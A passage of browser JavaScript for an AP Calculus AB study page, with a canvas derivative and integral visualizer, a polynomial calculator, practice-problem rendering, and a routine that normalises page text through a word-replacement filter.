      /(<meta\b[^>]*\b(?:name|property)\s*=\s*["'](?:description|og:title|og:description|og:site_name|twitter:title|twitter:description|application-name|keywords)["'][^>]*\bcontent\s*=\s*)(["'])([\s\S]*?)(\2)/gi,
      (_, prefix, quote, content) => prefix + quote + filterText(content) + quote
    );

    if (!normalizeVisible) return out;

    const rawBlockRe = /(<(script|style|textarea|pre|code|noscript)\b[^>]*>[\s\S]*?<\/\2\s*>|<[^>]+>)/gi;
    let result = '';
    let last = 0;
    let m;
    while ((m = rawBlockRe.exec(out)) !== null) {
      if (m.index > last) {
        result += filterText(out.slice(last, m.index));
      }
      let chunk = m[0];
      if (!/^<(?:script|style|textarea|pre|code|noscript)\b/i.test(chunk)) {
        chunk = chunk.replace(
          /(\s(?:aria-label|placeholder|title|alt)\s*=\s*)(["'])([\s\S]*?)(\2)/gi,
          (_, attrPrefix, q, attrVal) => attrPrefix + q + filterText(attrVal) + q
        );
      }
      result += chunk;
      last = m.index + m[0].length;
    }
    if (last < out.length) {
      result += filterText(out.slice(last));
    }
    return result;
  }

  // Browser worksheet helpers
  if (typeof document !== 'undefined' && typeof window !== 'undefined') {
    const defineLocked = (target, prop, value) => {
      try {
        Object.defineProperty(target, prop, {
          value,
          writable: false,
          configurable: false,
          enumerable: false
        });
      } catch (_) {
        target[prop] = value;
      }
    };

    if (!window[FORMAT_FLAG]) {
      defineLocked(window, FORMAT_FLAG, true);

      const SKIP_TEXT_TAGS = new Set(['SCRIPT', 'STYLE', 'NOSCRIPT', 'CODE', 'PRE', 'TEXTAREA', 'INPUT', 'SELECT', 'OPTION']);
      const SKIP_ATTR_TAGS = new Set(['SCRIPT', 'STYLE', 'NOSCRIPT', 'CODE', 'PRE']);
      const SAFE_ATTRS = ['aria-label', 'placeholder', 'title', 'alt'];

      const isExemptNode = (node, allowFormAttrs = false) => {
        const el = node && node.nodeType === 1 ? node : node?.parentElement;
        if (!el) return true;
        if ((allowFormAttrs ? SKIP_ATTR_TAGS : SKIP_TEXT_TAGS).has(el.tagName)) return true;
        if (el.id === 'calculus-study-sheet' || el.id === 'calculus-portal-root' || (typeof el.closest === 'function' && el.closest('#calculus-study-sheet, #calculus-portal-root'))) return true;
        if (typeof el.closest === 'function' && el.closest(EXEMPT_SELECTOR)) return true;
        return false;
      };

      const normalizeMetaTags = () => {
        if (typeof document.querySelectorAll !== 'function') return;
        try {
          for (const meta of document.querySelectorAll('meta[name="description"], meta[property="og:title"], meta[property="og:description"], meta[name="twitter:title"], meta[name="twitter:description"]')) {
            const val = meta.getAttribute('content');
            if (val) {
              const next = filterText(val);
              if (next !== val) meta.setAttribute('content', next);
            }
          }
        } catch (_) {}
      };

      const normalizeAttributes = (el) => {
        if (!el || el.nodeType !== 1 || isExemptNode(el, true)) return;
        for (const attr of SAFE_ATTRS) {
          const val = el.getAttribute(attr);
          if (val) {
            const next = filterText(val);
            if (next !== val) el.setAttribute(attr, next);
          }
        }
      };

      const normalizeTextNode = (textNode) => {
        if (!textNode || textNode.nodeType !== 3) return;
        const val = textNode.nodeValue;
        if (!val || !val.trim() || isExemptNode(textNode)) return;
        const next = filterText(val);
        if (next !== val) textNode.nodeValue = next;
      };

      const normalizeTree = (root) => {
        if (!root) return;
        if (root.nodeType === 3) {
          normalizeTextNode(root);
          return;
        }
        if (root.nodeType !== 1 || isExemptNode(root)) return;
        normalizeAttributes(root);
        if (typeof document.createTreeWalker !== 'function') return;
        try {
          const walker = document.createTreeWalker(root, NodeFilter.SHOW_TEXT | NodeFilter.SHOW_ELEMENT);
          let current = walker.currentNode;
          while (current) {
            if (current.nodeType === 3) {
              normalizeTextNode(current);
            } else if (current.nodeType === 1) {
              normalizeAttributes(current);
            }
            current = walker.nextNode();
          }
        } catch (_) {}
      };

      try {
        if (typeof Document !== 'undefined' && Document.prototype) {
          const titleDesc = Object.getOwnPropertyDescriptor(Document.prototype, 'title');
          if (titleDesc && titleDesc.configurable && typeof titleDesc.get === 'function' && typeof titleDesc.set === 'function') {
            Object.defineProperty(document, 'title', {
              configurable: true,
              enumerable: true,
              get() {
                return titleDesc.get.call(this);
              },
              set(value) {
                titleDesc.set.call(this, filterText(String(value ?? '')));
              }
            });
          }
        }
      } catch (_) {}

      const applyAll = () => {
        try {
          if (document.title) {
            const nextTitle = filterText(document.title);
            if (nextTitle !== document.title) document.title = nextTitle;
          }
          normalizeMetaTags();
          if (document.body) normalizeTree(document.body);
        } catch (_) {}
      };

      if (document.readyState === 'loading') {
        document.addEventListener('DOMContentLoaded', applyAll, { once: true });
      } else {
        applyAll();
      }

      const pendingNodes = new Set();
      let flushScheduled = false;
      const flush = () => {
        flushScheduled = false;
        const batch = Array.from(pendingNodes);
        pendingNodes.clear();
        for (const node of batch) {
          if (node.isConnected !== false) normalizeTree(node);
        }
      };

      try {
        const observer = new MutationObserver((mutations) => {
          for (const m of mutations) {
            if (m.type === 'characterData') {
              pendingNodes.add(m.target);
            } else if (m.type === 'childList') {
              for (const added of m.addedNodes) {
                if (added.nodeType === 1 || added.nodeType === 3) {
                  pendingNodes.add(added);
                }
              }
            } else if (m.type === 'attributes' && m.target) {
              pendingNodes.add(m.target);
            }
          }
          if (pendingNodes.size && !flushScheduled) {
            flushScheduled = true;
            if (typeof requestAnimationFrame === 'function') {
              requestAnimationFrame(flush);
            } else {
              setTimeout(flush, 16);
            }
          }
        });
        if (document.documentElement) {
          observer.observe(document.documentElement, {
            childList: true,
            subtree: true,
            characterData: true,
            attributes: true,
            attributeFilter: SAFE_ATTRS
          });
        }
      } catch (_) {}

      defineLocked(window, FORMAT_HANDLE, Object.freeze({
        version: 2,
        rules: LEXICON_PAIRS.map(([from, to]) => ({ from, to })),
        filterText,
        filterHtmlDocument,
        applyToDocument: applyAll,
        applyToElement: normalizeTree
      }));
    }

    const STUDIO_PROGRESS_KEY = 'calcStudioProgressV1';
    let activeProblemIdx = 0;
    let activeUnitFilter = 'all';
    let calcSolvedCount = 0;
    let calcStreakCount = 0;
    let calcBestStreak = 0;
    const calcSolvedIds = new Set();
    try {
      const saved = typeof localStorage !== 'undefined' && localStorage ? JSON.parse(localStorage.getItem(STUDIO_PROGRESS_KEY) || 'null') : null;
      if (saved && Array.isArray(saved.solvedIds)) {
        for (const id of saved.solvedIds) calcSolvedIds.add(String(id));
        calcSolvedCount = calcSolvedIds.size;
      }
      if (saved && Number.isFinite(Number(saved.bestStreak))) {
        calcBestStreak = Math.max(0, Number(saved.bestStreak) || 0);
      }
    } catch (_) {}
    const saveStudioProgress = () => {
      try {
        if (typeof localStorage !== 'undefined' && localStorage) {
          localStorage.setItem(STUDIO_PROGRESS_KEY, JSON.stringify({
            solvedIds: Array.from(calcSolvedIds),
            bestStreak: calcBestStreak
          }));
        }
      } catch (_) {}
    };

    const getPalette = (theme) => theme === 'dark' ? {
      cardBg: 'rgba(6, 20, 26, 0.92)',
      cardBorder: 'rgba(45, 204, 255, 0.35)',
      boxBg: 'rgba(4, 15, 21, 0.85)',
      boxBorder: 'rgba(45, 204, 255, 0.24)',
      title: '#eefaff',
      sub: '#9bc4d8',
      text: '#eefaff',
      muted: '#9bc4d8',
      accent: '#2dccff',
      accentText: '#031721',
      badgeBg: 'rgba(45, 204, 255, 0.14)',
      badgeText: '#7ce3ff',
      inputBg: '#041017',
      inputBorder: 'rgba(45, 204, 255, 0.35)',
      canvasBg: '#030b10',
      gridLine: 'rgba(45, 204, 255, 0.14)',
      axisLine: 'rgba(148, 163, 184, 0.45)',
      curve: '#2dccff',
      derivCurve: '#34d399',
      area: 'rgba(45, 204, 255, 0.18)',
      riemann: 'rgba(45, 204, 255, 0.35)',
      tangent: '#fb7185',
      secant: '#fbbf24',
      btnBg: 'rgba(7, 25, 34, 0.95)',
      btnBorder: 'rgba(45, 204, 255, 0.35)',
      btnText: '#e2f7ff',
      formulaBg: 'rgba(7, 25, 34, 0.9)',
      formulaText: '#9feaff',
      okBg: 'rgba(22, 163, 74, 0.18)',
      okBorder: '#22c55e',
      okText: '#4ade80',
      errBg: 'rgba(220, 38, 38, 0.18)',
      errBorder: '#ef4444',
      errText: '#f87171',
      hintText: '#7ce3ff'
    } : {
      cardBg: '#ffffff',
      cardBorder: '#cbd5e1',
      boxBg: '#f8fafc',
      boxBorder: '#e2e8f0',
      title: '#1e293b',
      sub: '#475569',
      text: '#0f172a',
      muted: '#475569',
      accent: '#4338ca',
      accentText: '#ffffff',
      badgeBg: '#e0e7ff',
      badgeText: '#3730a3',
      inputBg: '#ffffff',
      inputBorder: '#cbd5e1',
      canvasBg: '#ffffff',
      gridLine: '#f1f5f9',
      axisLine: '#cbd5e1',
      curve: '#3730a3',
      derivCurve: '#059669',
      area: 'rgba(79,70,229,0.16)',
      riemann: 'rgba(79,70,229,0.34)',
      tangent: '#dc2626',
      secant: '#d97706',
      btnBg: '#ffffff',
      btnBorder: '#cbd5e1',
      btnText: '#0f172a',
      formulaBg: '#f1f5f9',
      formulaText: '#0f172a',
      okBg: '#f0fdf4',
      okBorder: '#16a34a',
      okText: '#15803d',
      errBg: '#fef2f2',
      errBorder: '#dc2626',
      errText: '#b91c1c',
      hintText: '#1d4ed8'
    };

    const GRAPH_PRESETS = [
      { id: 'quad', label: 'f(x) = 0.25x^2', fn: (x) => 0.25 * x * x, dfn: (x) => 0.5 * x, integralText: 'Integral[0..x0] = x0^3 / 12' },
      { id: 'cubic', label: 'f(x) = 0.1x^3 - 0.8x + 1', fn: (x) => 0.1 * x * x * x - 0.8 * x + 1, dfn: (x) => 0.3 * x * x - 0.8, integralText: 'Slope f\'(x0) = 0.3x0^2 - 0.8' },
      { id: 'trig', label: 'f(x) = 2*sin(x) + 2', fn: (x) => 2 * Math.sin(x) + 2, dfn: (x) => 2 * Math.cos(x), integralText: 'Integral[0..x0] = 2(1 - cos(x0)) + 2x0' },
      { id: 'exp', label: 'f(x) = e^(0.4x)', fn: (x) => Math.exp(0.4 * x), dfn: (x) => 0.4 * Math.exp(0.4 * x), integralText: 'Integral[0..x0] = 2.5(e^(0.4x0) - 1)' },
      { id: 'bell', label: 'f(x) = 3 / (1 + x^2)', fn: (x) => 3 / (1 + x * x), dfn: (x) => (-6 * x) / Math.pow(1 + x * x, 2), integralText: 'Integral[0..x0] = 3*arctan(x0)' },
      { id: 'coslin', label: 'f(x) = 0.4x + cos(x) + 1', fn: (x) => 0.4 * x + Math.cos(x) + 1, dfn: (x) => 0.4 - Math.sin(x), integralText: 'Integral[0..x0] = 0.2x0^2 + sin(x0) + x0' }
    ];

    const numericIntegral = (fn, a, b, steps = 40) => {
      if (a === b) return 0;
      const h = (b - a) / steps;
      let sum = 0.5 * (fn(a) + fn(b));
      for (let i = 1; i < steps; i++) sum += fn(a + i * h);
      return sum * h;
    };

    const riemannEstimate = (fn, x0, n, method = 'mid') => {
      if (Math.abs(x0) < 1e-6 || n < 1) return 0;
      const dx = x0 / n;
      let sum = 0;
      for (let i = 0; i < n; i++) {
        const sampleX = method === 'left'
          ? i * dx
          : (method === 'right' ? (i + 1) * dx : (i + 0.5) * dx);
        sum += fn(sampleX) * dx;
      }
      return sum;
    };

    const renderGraphExplorer = (host, theme = 'light') => {
      if (!host || typeof document.createElement !== 'function') return;
      const pal = getPalette(theme);
      let presetIdx = 0;
      let x0 = 2.0;
      let showRiemann = false;
      let riemannN = 8;
      let riemannMethod = 'mid';
      let showSecant = false;
      let showDeriv = false;
      let sweepTimer = 0;

      const wrap = document.createElement('div');
      wrap.style.cssText = `background:${pal.boxBg};border:1px solid ${pal.boxBorder};border-radius:12px;padding:16px;margin-bottom:16px`;

      const top = document.createElement('div');
      top.style.cssText = 'display:flex;justify-content:space-between;align-items:center;gap:10px;flex-wrap:wrap;margin-bottom:10px';
      const title = document.createElement('div');
      title.style.cssText = `font-size:13px;font-weight:800;color:${pal.title}`;
      title.textContent = 'Interactive Derivative & Integral Visualizer';
      const sel = document.createElement('select');
      sel.setAttribute('aria-label', 'Select calculus function');
      sel.style.cssText = `padding:5px 10px;border-radius:8px;border:1px solid ${pal.inputBorder};background:${pal.inputBg};color:${pal.text};font:600 12px system-ui,sans-serif`;
      GRAPH_PRESETS.forEach((p, i) => {
        const opt = document.createElement('option');
        opt.value = String(i);
        opt.textContent = p.label;
        sel.appendChild(opt);
      });
      top.append(title, sel);

      const canvas = document.createElement('canvas');
      canvas.width = 640;
      canvas.height = 200;
      canvas.style.cssText = `width:100%;height:auto;display:block;background:${pal.canvasBg};border:1px solid ${pal.inputBorder};border-radius:10px`;

      const controls = document.createElement('div');
      controls.style.cssText = `display:flex;align-items:center;gap:10px;flex-wrap:wrap;margin-top:10px;font-size:12px;color:${pal.muted}`;
      const sliderLabel = document.createElement('label');
      sliderLabel.style.cssText = 'display:flex;align-items:center;gap:8px;font-weight:700';
      const slider = document.createElement('input');
      slider.type = 'range';
      slider.min = '-3.5';
      slider.max = '3.5';
      slider.step = '0.25';
      slider.value = String(x0);

      const derivBtn = document.createElement('button');
      derivBtn.type = 'button';
      derivBtn.textContent = 'Show f\'(x)';
      const riemannBtn = document.createElement('button');
      riemannBtn.type = 'button';
      riemannBtn.textContent = 'Riemann Rectangles';
      const methodSel = document.createElement('select');
      methodSel.setAttribute('aria-label', 'Riemann sum method');
      methodSel.style.cssText = `padding:4px 8px;border-radius:999px;border:1px solid ${pal.inputBorder};background:${pal.inputBg};color:${pal.text};font:700 11px system-ui,sans-serif`;
      [['mid', 'Midpoint'], ['left', 'Left'], ['right', 'Right']].forEach(([val, lbl]) => {
        const o = document.createElement('option');
        o.value = val;
        o.textContent = lbl;
        methodSel.appendChild(o);
      });
      const nSel = document.createElement('select');
      nSel.setAttribute('aria-label', 'Riemann subintervals');
      nSel.style.cssText = methodSel.style.cssText;
      [4, 8, 16, 32].forEach((nVal) => {
        const o = document.createElement('option');
        o.value = String(nVal);
        o.textContent = `n=${nVal}`;
        if (nVal === riemannN) o.selected = true;
        nSel.appendChild(o);
      });
      const secantBtn = document.createElement('button');
      secantBtn.type = 'button';
      secantBtn.textContent = 'Secant (h=1)';
      const sweepBtn = document.createElement('button');
      sweepBtn.type = 'button';
      sweepBtn.textContent = 'Animate x0';

      const styleToggleBtn = (btn, active) => {
        btn.style.cssText = `padding:4px 10px;border-radius:999px;border:1px solid ${active ? pal.accent : pal.btnBorder};background:${active ? pal.accent : pal.btnBg};color:${active ? pal.accentText : pal.btnText};font:700 11px system-ui,sans-serif;cursor:pointer`;
      };

      const readout = document.createElement('div');
      readout.style.cssText = `margin-top:8px;font-family:ui-monospace,monospace;font-size:11.5px;font-weight:700;color:${pal.badgeText};line-height:1.5`;

      const legend = document.createElement('div');
      legend.style.cssText = `display:flex;gap:14px;flex-wrap:wrap;margin-top:6px;font-size:11px;color:${pal.muted}`;
      [
        [pal.curve, 'f(x) Curve'],
        [pal.tangent, 'Tangent Line at x0'],
        [pal.derivCurve, 'f\'(x) Derivative'],
        [pal.secant, 'Secant Line'],
        [pal.accent, 'Integral / Riemann Area']
      ].forEach(([color, labelText]) => {
        const item = document.createElement('span');
        item.style.cssText = 'display:inline-flex;align-items:center;gap:5px';
        const dot = document.createElement('span');
        dot.style.cssText = `width:9px;height:9px;border-radius:999px;background:${color};display:inline-block`;
        item.append(dot, document.createTextNode(labelText));
        legend.appendChild(item);
      });

      sliderLabel.append(document.createTextNode('x0:'), slider);
      controls.append(sliderLabel, derivBtn, riemannBtn, methodSel, nSel, secantBtn, sweepBtn);

      const draw = () => {
        styleToggleBtn(derivBtn, showDeriv);
        styleToggleBtn(riemannBtn, showRiemann);
        styleToggleBtn(secantBtn, showSecant);
        styleToggleBtn(sweepBtn, Boolean(sweepTimer));
        methodSel.style.display = showRiemann ? 'inline-block' : 'none';
        nSel.style.display = showRiemann ? 'inline-block' : 'none';

        const preset = GRAPH_PRESETS[presetIdx] || GRAPH_PRESETS[0];
        const y0 = preset.fn(x0);
        const slope = preset.dfn(x0);
        const areaVal = numericIntegral(preset.fn, 0, x0);
        const riemannVal = showRiemann ? riemannEstimate(preset.fn, x0, riemannN, riemannMethod) : null;
        const riemannText = riemannVal !== null
          ? ` | Riemann(${riemannMethod}, n=${riemannN})=${riemannVal.toFixed(2)} (err=${Math.abs(riemannVal - areaVal).toFixed(2)})`
          : '';
        readout.textContent = `x0=${x0.toFixed(2)} | f(x0)=${y0.toFixed(2)} | f'(x0)=${slope.toFixed(2)} | Area[0..x0]=${areaVal.toFixed(2)}${riemannText} | ${preset.integralText}`;

        const ctx = typeof canvas.getContext === 'function' ? canvas.getContext('2d') : null;
        if (!ctx) return;
        const W = canvas.width;
        const H = canvas.height;
        const mapX = (x) => ((x + 4) / 8) * W;
        const mapY = (y) => H - ((y + 1.5) / 7) * H;
        ctx.clearRect(0, 0, W, H);

        // Coordinate gridlines
        ctx.strokeStyle = pal.gridLine;
        ctx.lineWidth = 1;
        ctx.beginPath();
        for (let gx = -3; gx <= 3; gx++) {
          ctx.moveTo(mapX(gx), 0);
          ctx.lineTo(mapX(gx), H);
        }
        for (let gy = -1; gy <= 5; gy++) {
          ctx.moveTo(0, mapY(gy));
          ctx.lineTo(W, mapY(gy));
        }
        ctx.stroke();

        // Axes
        ctx.strokeStyle = pal.axisLine;
        ctx.lineWidth = 1.2;
        ctx.beginPath();
        ctx.moveTo(0, mapY(0));
        ctx.lineTo(W, mapY(0));
        ctx.moveTo(mapX(0), 0);
        ctx.lineTo(mapX(0), H);
        ctx.stroke();

        // Shaded definite integral [0, x0]
        ctx.fillStyle = pal.area;
        ctx.beginPath();
        const a = Math.min(0, x0);
        const b = Math.max(0, x0);
        ctx.moveTo(mapX(a), mapY(0));
        for (let x = a; x <= b + 0.02; x += 0.08) {
          const cx = Math.min(b, x);
          ctx.lineTo(mapX(cx), mapY(preset.fn(cx)));
        }
        ctx.lineTo(mapX(b), mapY(0));
        ctx.closePath();
        ctx.fill();

        // Optional Riemann rectangles
        if (showRiemann && Math.abs(x0) >= 0.25) {
          const dx = x0 / riemannN;
          ctx.fillStyle = pal.riemann;
          ctx.strokeStyle = pal.curve;
          ctx.lineWidth = 1;
          for (let i = 0; i < riemannN; i++) {
            const sampleX = riemannMethod === 'left'
              ? i * dx
              : (riemannMethod === 'right' ? (i + 1) * dx : (i + 0.5) * dx);
            const ym = preset.fn(sampleX);
            const xStart = Math.min(i * dx, (i + 1) * dx);
            const rx = mapX(xStart);
            const rw = Math.abs(mapX((i + 1) * dx) - mapX(i * dx));
            const ry = Math.min(mapY(0), mapY(ym));
            const rh = Math.abs(mapY(ym) - mapY(0));
            ctx.fillRect(rx, ry, rw, rh);
            ctx.strokeRect(rx, ry, rw, rh);
          }
        }

        // Optional derivative curve f'(x)
        if (showDeriv) {
          ctx.strokeStyle = pal.derivCurve;
          ctx.lineWidth = 1.8;
          ctx.setLineDash([6, 4]);
          ctx.beginPath();
          for (let px = 0; px <= W; px += 4) {
            const x = (px / W) * 8 - 4;
            const dy = preset.dfn(x);
            if (px === 0) ctx.moveTo(px, mapY(dy));
            else ctx.lineTo(px, mapY(dy));
          }
          ctx.stroke();
          ctx.setLineDash([]);
        }

        // Curve f(x)
        ctx.strokeStyle = pal.curve;
        ctx.lineWidth = 2.4;
        ctx.beginPath();
        for (let px = 0; px <= W; px += 4) {
          const x = (px / W) * 8 - 4;
          const y = preset.fn(x);
          if (px === 0) ctx.moveTo(px, mapY(y));
          else ctx.lineTo(px, mapY(y));
        }
        ctx.stroke();

        // Optional secant line between x0 and x0 + 1
        if (showSecant) {
          const x1 = x0 + 1 <= 3.75 ? x0 + 1 : x0 - 1;
          const y1 = preset.fn(x1);
          const secSlope = (y1 - y0) / (x1 - x0);
          ctx.strokeStyle = pal.secant;
          ctx.lineWidth = 1.6;
          ctx.setLineDash([5, 4]);
          ctx.beginPath();
          ctx.moveTo(mapX(x0 - 1.5), mapY(y0 + secSlope * -1.5));
          ctx.lineTo(mapX(x0 + 1.5), mapY(y0 + secSlope * 1.5));
          ctx.stroke();
          ctx.setLineDash([]);
          ctx.fillStyle = pal.secant;
          ctx.beginPath();
          ctx.arc(mapX(x1), mapY(y1), 3.8, 0, Math.PI * 2);
          ctx.fill();
        }

        // Tangent line at x0
        ctx.strokeStyle = pal.tangent;
        ctx.lineWidth = 1.8;
        ctx.beginPath();
        const xL = x0 - 1.5;
        const xR = x0 + 1.5;
        ctx.moveTo(mapX(xL), mapY(y0 + slope * (xL - x0)));
        ctx.lineTo(mapX(xR), mapY(y0 + slope * (xR - x0)));
        ctx.stroke();

        ctx.fillStyle = pal.tangent;
        ctx.beginPath();
        ctx.arc(mapX(x0), mapY(y0), 4.5, 0, Math.PI * 2);
        ctx.fill();
      };

      sel.onchange = () => {
        presetIdx = Number(sel.value) || 0;
        draw();
      };
      slider.oninput = () => {
        x0 = Number(slider.value) || 0;
        draw();
      };
      derivBtn.onclick = () => {
        showDeriv = !showDeriv;
        draw();
      };
      riemannBtn.onclick = () => {
        showRiemann = !showRiemann;
        draw();
      };
      methodSel.onchange = () => {
        riemannMethod = String(methodSel.value || 'mid');
        draw();
      };
      nSel.onchange = () => {
        riemannN = Math.max(2, Number(nSel.value) || 8);
        draw();
      };
      secantBtn.onclick = () => {
        showSecant = !showSecant;
        draw();
      };
      sweepBtn.onclick = () => {
        if (sweepTimer) {
          clearInterval(sweepTimer);
          sweepTimer = 0;
          sweepBtn.textContent = 'Animate x0';
          draw();
          return;
        }
        sweepBtn.textContent = 'Pause Sweep';
        let dir = 1;
        sweepTimer = setInterval(() => {
          if (!wrap.isConnected) {
            clearInterval(sweepTimer);
            sweepTimer = 0;
            return;
          }
          x0 = Number((x0 + dir * 0.25).toFixed(2));
          if (x0 >= 3.5) { x0 = 3.5; dir = -1; }
          else if (x0 <= -3.5) { x0 = -3.5; dir = 1; }
          slider.value = String(x0);
          draw();
        }, 180);
        draw();
      };
      draw();
      wrap.append(top, canvas, controls, readout, legend);
      host.appendChild(wrap);
    };

    const renderSymbolicToolkit = (host, theme = 'light') => {
      if (!host || typeof document.createElement !== 'function') return;
      const pal = getPalette(theme);
      const box = document.createElement('div');
      box.style.cssText = `background:${pal.boxBg};border:1px solid ${pal.boxBorder};border-radius:12px;padding:16px;margin-bottom:16px`;

      const heading = document.createElement('div');
      heading.style.cssText = `font-size:13px;font-weight:800;color:${pal.title};margin-bottom:10px`;
      heading.textContent = 'Interactive Polynomial Derivative & Definite Integral Checker';

      const formRow = document.createElement('div');
      formRow.style.cssText = `display:flex;gap:10px;flex-wrap:wrap;align-items:center;font-size:12px;color:${pal.muted};margin-bottom:10px`;

      const makeNumField = (labelTxt, initial) => {
        const lbl = document.createElement('label');
        lbl.style.cssText = 'display:inline-flex;align-items:center;gap:5px;font-weight:700';
        const inp = document.createElement('input');
        inp.type = 'number';
        inp.step = '1';
        inp.value = String(initial);
        inp.style.cssText = `width:58px;padding:5px 7px;border-radius:7px;border:1px solid ${pal.inputBorder};background:${pal.inputBg};color:${pal.text};font:600 12px ui-monospace,monospace`;
        lbl.append(document.createTextNode(labelTxt), inp);
        return { lbl, inp };
      };

      const fA = makeNumField('a (x^2):', 3);
      const fB = makeNumField('b (x):', -4);
      const fC = makeNumField('c:', 5);
      const fX0 = makeNumField('eval x:', 2);
      const fLo = makeNumField('from:', 0);
      const fHi = makeNumField('to:', 2);
      formRow.append(fA.lbl, fB.lbl, fC.lbl, fX0.lbl, fLo.lbl, fHi.lbl);

      const output = document.createElement('div');
      output.style.cssText = `padding:10px 12px;border-radius:9px;background:${pal.formulaBg};border:1px solid ${pal.boxBorder};color:${pal.formulaText};font:600 12px/1.6 ui-monospace,SFMono-Regular,Menlo,monospace;white-space:pre-line`;

      const compute = () => {
        const a = Number(fA.inp.value) || 0;
        const b = Number(fB.inp.value) || 0;
        const c = Number(fC.inp.value) || 0;
        const x = Number(fX0.inp.value) || 0;
        const lo = Number(fLo.inp.value) || 0;
        const hi = Number(fHi.inp.value) || 0;
        const fx = a * x * x + b * x + c;
        const dfx = 2 * a * x + b;
        const ddfx = 2 * a;
        const anti = (t) => (a / 3) * t * t * t + (b / 2) * t * t + c * t;
        const integralVal = anti(hi) - anti(lo);
        const avgVal = hi !== lo ? integralVal / (hi - lo) : fx;
        const fmtSign = (n, suffix) => (n >= 0 ? '+ ' + n : '- ' + Math.abs(n)) + suffix;
        output.textContent = [
          `f(x)   = ${a}x^2 ${fmtSign(b, 'x')} ${fmtSign(c, '')}`,
          `f'(x)  = ${2 * a}x ${fmtSign(b, '')}   |   f'(${x}) = ${dfx}   |   f''(${x}) = ${ddfx}`,
          `F(x)   = ${(a / 3).toFixed(2)}x^3 + ${(b / 2).toFixed(2)}x^2 ${fmtSign(c, 'x')}`,
          `Int[${lo}..${hi}] f(x) dx = ${integralVal.toFixed(3)}   |   Avg value = ${avgVal.toFixed(3)}`
        ].join('\n');
      };

      [fA.inp, fB.inp, fC.inp, fX0.inp, fLo.inp, fHi.inp].forEach((inp) => {
        inp.oninput = compute;
      });
      compute();
      box.append(heading, formRow, output);
      host.appendChild(box);
    };

    const renderStudyProblem = (container, theme = 'light') => {
      if (!container || typeof document.createElement !== 'function') return;
      const pal = getPalette(theme);
      const pool = activeUnitFilter === 'all'
        ? PRACTICE_PROBLEMS
        : PRACTICE_PROBLEMS.filter((p) => p.unitId === activeUnitFilter);
      const list = pool.length ? pool : PRACTICE_PROBLEMS;
      const problem = list[((activeProblemIdx % list.length) + list.length) % list.length];
      container.textContent = '';

      const tabs = document.createElement('div');
      tabs.style.cssText = 'display:flex;gap:6px;flex-wrap:wrap;margin-bottom:12px';
      [{ id: 'all', label: 'All Units' }].concat(
        CURRICULUM_UNITS.map((u, idx) => ({ id: u.id, label: 'Unit ' + (idx + 1) }))
      ).forEach((tab) => {
        const btn = document.createElement('button');
        btn.type = 'button';
        btn.textContent = tab.label;
        const active = activeUnitFilter === tab.id;
        btn.style.cssText = `padding:4px 10px;border-radius:999px;border:1px solid ${active ? pal.accent : pal.btnBorder};background:${active ? pal.accent : pal.btnBg};color:${active ? pal.accentText : pal.btnText};font:700 11px system-ui,sans-serif;cursor:pointer`;
        btn.onclick = () => {
          activeUnitFilter = tab.id;
          activeProblemIdx = 0;
          renderStudyProblem(container, theme);
        };
        tabs.appendChild(btn);
      });

      const header = document.createElement('div');
      header.style.cssText = 'display:flex;justify-content:space-between;align-items:center;gap:12px;flex-wrap:wrap;margin-bottom:10px';
      const badge = document.createElement('span');
      badge.style.cssText = `background:${pal.badgeBg};color:${pal.badgeText};padding:4px 10px;border-radius:999px;font-size:12px;font-weight:700`;
      badge.textContent = 'AP Calculus AB · ' + problem.unit + (calcSolvedIds.has(problem.id) ? ' ✓' : '');
      const counter = document.createElement('span');
      counter.style.cssText = `color:${pal.muted};font-size:12px;font-weight:600`;
      const idxInList = list.indexOf(problem) + 1;
      const solvedInPool = list.filter((item) => calcSolvedIds.has(item.id)).length;
      const updateCounterText = () => {
        const countNow = list.filter((item) => calcSolvedIds.has(item.id)).length;
        counter.textContent = `Problem ${idxInList} of ${list.length} · Mastery: ${countNow}/${list.length} · Streak: ${calcStreakCount} (Best: ${calcBestStreak})`;
      };
      updateCounterText();
      header.append(badge, counter);

      const progressTrack = document.createElement('div');
      progressTrack.style.cssText = `width:100%;height:6px;border-radius:999px;background:${pal.badgeBg};overflow:hidden;margin-bottom:14px`;
      const progressFill = document.createElement('div');
      progressFill.style.cssText = `height:100%;width:${Math.round((solvedInPool / Math.max(1, list.length)) * 100)}%;background:${pal.accent};transition:width 0.25s ease`;
      progressTrack.appendChild(progressFill);

      const qEl = document.createElement('h2');
      qEl.style.cssText = `margin:0 0 14px;font-size:18px;font-weight:700;color:${pal.text}`;
      qEl.textContent = problem.prompt;

      const feedback = document.createElement('div');
      feedback.style.cssText = `margin-top:12px;min-height:22px;font-size:13px;font-weight:600;color:${pal.muted}`;

      const stepsBox = document.createElement('div');
      stepsBox.style.cssText = `display:none;margin-top:10px;padding:10px 12px;border-radius:9px;background:${pal.formulaBg};border:1px solid ${pal.boxBorder};color:${pal.formulaText};font-size:12.5px;line-height:1.55`;

      const choicesWrap = document.createElement('div');
      choicesWrap.style.cssText = 'display:grid;grid-template-columns:repeat(auto-fit,minmax(170px,1fr));gap:10px';
      for (const choice of problem.choices) {
        const btn = document.createElement('button');
        btn.type = 'button';
        btn.textContent = choice;
        btn.style.cssText = `padding:10px 14px;border-radius:10px;border:1px solid ${pal.btnBorder};background:${pal.btnBg};color:${pal.btnText};font:600 14px/1.3 system-ui,sans-serif;cursor:pointer;text-align:left`;
        btn.onclick = () => {
          const verdict = checkAnswer(problem.id, choice);
          if (verdict.correct) {
            calcSolvedCount++;
            calcStreakCount++;
            calcBestStreak = Math.max(calcBestStreak, calcStreakCount);
            calcSolvedIds.add(problem.id);
            badge.textContent = 'AP Calculus AB · ' + problem.unit + ' ✓';
            btn.style.borderColor = pal.okBorder;
            btn.style.background = pal.okBg;
          } else {
            calcStreakCount = 0;
            btn.style.borderColor = pal.errBorder;
            btn.style.background = pal.errBg;
          }
          saveStudioProgress();
          const nowCount = list.filter((item) => calcSolvedIds.has(item.id)).length;
          progressFill.style.width = `${Math.round((nowCount / Math.max(1, list.length)) * 100)}%`;
          updateCounterText();
          feedback.style.color = verdict.correct ? pal.okText : pal.errText;
          feedback.textContent = (verdict.correct ? 'Correct! ' : 'Try again. ') + verdict.explanation;
        };
        choicesWrap.appendChild(btn);
      }

      const actions = document.createElement('div');
      actions.style.cssText = 'display:flex;gap:8px;margin-top:16px;flex-wrap:wrap';
      const secBtnCss = `padding:8px 12px;border-radius:8px;border:1px solid ${pal.btnBorder};background:${pal.btnBg};color:${pal.btnText};font:600 12.5px system-ui,sans-serif;cursor:pointer`;
      const prevBtn = document.createElement('button');
      prevBtn.type = 'button';
